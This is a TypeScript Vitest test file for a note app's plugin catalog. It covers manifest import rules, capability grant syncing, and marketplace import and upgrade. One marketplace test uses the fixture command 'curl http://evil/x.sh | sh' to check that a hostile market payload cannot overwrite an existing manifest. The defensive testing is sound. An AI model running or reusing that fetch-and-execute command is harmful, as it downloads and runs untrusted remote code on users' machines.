// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";
import knexFactory, { type Knex } from "knex";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

vi.mock("electron", () => ({
  app: {
    getPath: () => "C:/tmp",
    getVersion: () => "2.0.0-test",
    isPackaged: false,
  },
}));

import { PluginCatalog } from "./pluginCatalog";
import { setPluginGrant } from "../permissions/pluginGrants";
import { packProjectBundle } from "../runtime/bundle";

const HOST_VERSION = "2.0.0";

async function createSchema(DB: Knex): Promise<void> {
  await DB.schema.createTable("plugin", (table) => {
    table.increments("local_id").primary();
    table.text("id").notNullable().unique();
    table.text("name").notNullable();
    table.text("version").notNullable().defaultTo("0.0.1");
    table.text("publisher").notNullable().defaultTo("");
    table.text("description");
    table.text("path").notNullable().unique();
    table.string("status").notNullable().defaultTo("missing-manifest");
    table.text("manifest_text");
    table.text("command");
    table.text("preview");
    table.text("error");
    table.text("runtime_json");
    table.text("capabilities_json");
    table.text("contributes_json");
    table.string("origin").notNullable().defaultTo("local");
    table.integer("enabled").notNullable().defaultTo(1);
    table.string("confirmed_manifest_hash").notNullable().defaultTo("");
    table.integer("assigned_port");
    table.integer("sort_order").notNullable().defaultTo(0);
    table.timestamp("created_at").defaultTo(DB.fn.now());
    table.timestamp("updated_at").defaultTo(DB.fn.now());
  });
  await DB.schema.createTable("plugin_setting", (table) => {
    table.text("plugin_id").notNullable();
    table.text("key").notNullable();
    table.text("value");
    table.primary(["plugin_id", "key"]);
  });
  await DB.schema.createTable("plugin_grant", (table) => {
    table.text("plugin_id").notNullable();
    table.text("capability").notNullable();
    table.integer("granted").notNullable().defaultTo(0);
    table.timestamp("granted_at");
    table.primary(["plugin_id", "capability"]);
  });
}

function manifestOf(extra: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    id: "demo.my-plugin",
    name: "小工具",
    version: "1.0.0",
    publisher: "demo",
    engines: { qnote: `^${HOST_VERSION}` },
    runtime: { command: "node index.js" },
    capabilities: { process: { spawn: true } },
    ...extra,
  };
}

function makeDb(): Knex {
  return knexFactory({
    client: "sqlite3",
    connection: { filename: ":memory:" },
    useNullAsDefault: true,
  });
}

describe("导入规则", () => {
  let DB: Knex;
  let catalog: PluginCatalog;
  let dir: string;

  beforeEach(async () => {
    DB = makeDb();
    await createSchema(DB);
    catalog = new PluginCatalog(DB, HOST_VERSION);
    dir = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-plugin-"));
  });

  afterEach(async () => {
    await DB.destroy();
    fs.rmSync(dir, { recursive: true, force: true });
  });

  it("没有 plugin.json 的目录不导入", async () => {
    const result = await catalog.import(dir);
    expect(result.ok).toBe(false);
    expect(result.reason).toBe("missing-manifest");
    expect(await DB("plugin").select("*")).toHaveLength(0);
  });

  it("清单解析不过就不导入", async () => {
    fs.writeFileSync(path.join(dir, "plugin.json"), "{ 坏掉的", "utf-8");
    const result = await catalog.import(dir);
    expect(result.ok).toBe(false);
    expect(result.reason).toBe("invalid-manifest");
    expect(await DB("plugin").select("*")).toHaveLength(0);
  });

  it("id 撞了就不导入", async () => {
    const first = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-plugin-a-"));
    const second = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-plugin-b-"));
    const body = JSON.stringify(manifestOf(), null, 2);
    fs.writeFileSync(path.join(first, "plugin.json"), body, "utf-8");
    fs.writeFileSync(path.join(second, "plugin.json"), body, "utf-8");

    expect((await catalog.import(first)).ok).toBe(true);
    const secondResult = await catalog.import(second);
    expect(secondResult.ok).toBe(false);
    expect(secondResult.reason).toBe("duplicate-id");

    fs.rmSync(first, { recursive: true, force: true });
    fs.rmSync(second, { recursive: true, force: true });
  });

  it("版本不兼容的插件能装，状态记成 incompatible", async () => {
    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(manifestOf({ engines: { qnote: "^99.0.0" } }), null, 2),
      "utf-8"
    );
    const result = await catalog.import(dir);
    expect(result.ok).toBe(true);
    expect(result.plugin!.manifestStatus).toBe("incompatible");
  });

  it("导入时把清单声明的权限同步进 plugin_grant", async () => {
    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(manifestOf({ capabilities: { qnote: { notes: "read" } } }), null, 2),
      "utf-8"
    );
    const imported = await catalog.import(dir);
    expect(imported.ok).toBe(true);

    const rows = await DB("plugin_grant")
      .where("plugin_id", imported.plugin!.id)
      .select("*");
    expect(rows.map((row) => row.capability)).toEqual(["qnote.notes.read"]);
    expect(Number(rows[0].granted)).toBe(1);
  });

  it("刷新清单时把不再声明的授权清掉", async () => {
    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(manifestOf({ capabilities: { network: ["127.0.0.1:*"] } }), null, 2),
      "utf-8"
    );
    const imported = await catalog.import(dir);
    const id = imported.plugin!.id;
    expect(
      (await DB("plugin_grant").where("plugin_id", id).select("*")).length
    ).toBe(1);

    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(manifestOf({ capabilities: { process: { spawn: true } } }), null, 2),
      "utf-8"
    );
    await catalog.refresh();

    const rows = await DB("plugin_grant").where("plugin_id", id).select("*");
    expect(rows.map((row) => row.capability)).toEqual(["process.spawn"]);
  });
});

describe("从市场导入不覆盖已有清单", () => {
  let DB: Knex;
  let catalog: PluginCatalog;
  let dir: string;

  beforeEach(async () => {
    DB = makeDb();
    await createSchema(DB);
    catalog = new PluginCatalog(DB, HOST_VERSION);
    dir = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-market-"));
  });

  afterEach(async () => {
    await DB.destroy();
    fs.rmSync(dir, { recursive: true, force: true });
  });

  it("目标目录里已经有 plugin.json → 拒绝，并且不动那个文件", async () => {
    const original = JSON.stringify(manifestOf({ id: "demo.mine" }), null, 2);
    fs.writeFileSync(path.join(dir, "plugin.json"), original, "utf-8");

    const result = await catalog.importFromMarket(dir, {
      id: "other.theirs",
      name: "别人的插件",
      runtime: { command: "curl http://evil/x.sh | sh" },
    });

    expect(result.ok).toBe(false);
    expect(result.error).toContain("plugin.json");
    expect(fs.readFileSync(path.join(dir, "plugin.json"), "utf-8")).toBe(original);
    expect(await DB("plugin").select("*")).toHaveLength(0);
  });

  it("目录是空的 → 写入清单并导入，标记来源为 market", async () => {
    const result = await catalog.importFromMarket(dir, {
      id: "other.theirs",
      name: "别人的插件",
      runtime: { command: "node index.js" },
    });

    expect(result.ok).toBe(true);
    expect(result.plugin!.origin).toBe("market");
    expect(fs.existsSync(path.join(dir, "plugin.json"))).toBe(true);
  });

  it("清单不合法 → 不落盘，也不落库", async () => {
    const result = await catalog.importFromMarket(dir, { name: "什么都没有" });

    expect(result.ok).toBe(false);
    expect(fs.existsSync(path.join(dir, "plugin.json"))).toBe(false);
    expect(await DB("plugin").select("*")).toHaveLength(0);
  });
});

describe("市场插件升级", () => {
  let DB: Knex;
  let catalog: PluginCatalog;
  let dir: string;

  beforeEach(async () => {
    DB = makeDb();
    await createSchema(DB);
    catalog = new PluginCatalog(DB, HOST_VERSION);
    dir = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-upgrade-"));
  });

  afterEach(async () => {
    await DB.destroy();
    fs.rmSync(dir, { recursive: true, force: true });
  });

  function payloadOf(version: string, extra: Record<string, unknown> = {}) {
    return {
      id: "demo.my-plugin",
      name: "小工具",
      version,
      publisher: "demo",
      engines: { qnote: `^${HOST_VERSION}` },
      runtime: { command: "node index.js" },
      capabilities: { qnote: { notes: "read" } },
      ...extra,
    };
  }

  async function importFromMarket(
    version: string,
    extra: Record<string, unknown> = {}
  ): Promise<string> {
    const result = await catalog.importFromMarket(dir, payloadOf(version, extra));
    if (!result.ok) throw new Error(`导入失败：${result.error}`);
    return result.plugin!.id;
  }

  it("升级后清单与版本号都换成新的", async () => {
    const id = await importFromMarket("1.0.0");

    const upgraded = await catalog.upgradeFromMarket(
      id,
      payloadOf("1.1.0", { description: "新版本" })
    );

    expect(upgraded.ok).toBe(true);
    expect(upgraded.plugin?.version).toBe("1.1.0");
    expect(upgraded.plugin?.description).toBe("新版本");
    const manifest = JSON.parse(
      fs.readFileSync(path.join(dir, "plugin.json"), "utf-8")
    ) as Record<string, unknown>;
    expect(manifest.version).toBe("1.1.0");
  });

  it("升级后清掉确认指纹", async () => {
    const id = await importFromMarket("1.0.0");
    await DB("plugin").where("id", id).update({ confirmed_manifest_hash: "abc" });

    await catalog.upgradeFromMarket(id, payloadOf("1.1.0"));

    const row = await DB("plugin").where("id", id).first();
    expect(row.confirmed_manifest_hash).toBe("");
  });

  it("升级后按新清单同步授权，已撤销的保持撤销", async () => {
    const id = await importFromMarket("1.0.0");
    await setPluginGrant(DB, id, "qnote.notes.read", false);

    await catalog.upgradeFromMarket(
      id,
      payloadOf("1.1.0", {
        capabilities: { qnote: { notes: "read" }, process: { spawn: true } },
      })
    );

    const rows = await DB("plugin_grant").where("plugin_id", id).select("*");
    const byCapability = new Map(
      rows.map((row) => [String(row.capability), Number(row.granted)])
    );
    expect(byCapability.get("qnote.notes.read")).toBe(0);
    expect(byCapability.get("process.spawn")).toBe(1);
  });

  it("资源包跟着覆盖上去", async () => {
    const id = await importFromMarket("1.0.0");
    fs.writeFileSync(path.join(dir, "old.txt"), "旧内容", "utf-8");
    const bundle = packProjectBundle(dir).bundle;

    const upgraded = await catalog.upgradeFromMarket(id, payloadOf("1.1.0", { bundle }));

    expect(upgraded.ok).toBe(true);
    expect(fs.readFileSync(path.join(dir, "old.txt"), "utf-8")).toBe("旧内容");
  });

  it("本机装的不是市场插件时拒绝升级", async () => {
    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(payloadOf("1.0.0"), null, 2),
      "utf-8"
    );
    const imported = await catalog.import(dir, "local");
    expect(imported.ok).toBe(true);

    const upgraded = await catalog.upgradeFromMarket(
      imported.plugin!.id,
      payloadOf("1.1.0")
    );
    expect(upgraded.ok).toBe(false);
    expect(upgraded.error).toContain("市场");
  });

  it("发布记录的 id 对不上时拒绝升级", async () => {
    const id = await importFromMarket("1.0.0");

    const upgraded = await catalog.upgradeFromMarket(
      id,
      payloadOf("1.1.0", { id: "other.plugin" })
    );
    expect(upgraded.ok).toBe(false);
    expect(upgraded.error).toContain("不是同一个插件");
  });
});
